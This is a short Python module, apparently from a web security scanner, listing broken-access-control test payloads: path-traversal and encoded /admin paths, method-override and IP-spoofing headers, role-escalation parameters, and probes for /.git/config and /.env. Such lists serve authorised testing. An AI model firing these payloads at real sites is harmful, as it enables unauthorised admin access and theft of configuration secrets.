"""BAC (Broken Access Control) Module - Payloads"""
from typing import List, Dict

PAYLOADS: Dict[str, List[str]] = {
    "path_traversal": [
        "/admin", "/admin/", "/dashboard", "/api/admin",
        "/../admin", "/..%2fadmin", "/%2e%2e/admin",
    ],
    "method_bypass": [
        "X-HTTP-Method-Override: PUT", "X-HTTP-Method-Override: DELETE",
        "_method=PUT", "_method=DELETE",
    ],
    "header_bypass": [
        "X-Original-URL: /admin", "X-Rewrite-URL: /admin",
        "X-Forwarded-For: 127.0.0.1", "X-Real-IP: 127.0.0.1",
    ],
    "role_manipulation": [
        "role=admin", "isAdmin=true", "admin=1",
        '{"role":"admin"}', '{"isAdmin":true}',
    ],
    "endpoint_discovery": [
        "/api/users", "/graphql", "/api/swagger.json",
        "/.git/config", "/.env",
    ],
}

def get_all_payloads() -> List[str]:
    result = []
    for category in PAYLOADS.values():
        result.extend(category)
    return result

def get_category(category: str) -> List[str]:
    return PAYLOADS.get(category, [])

__all__ = ['PAYLOADS', 'get_all_payloads', 'get_category']
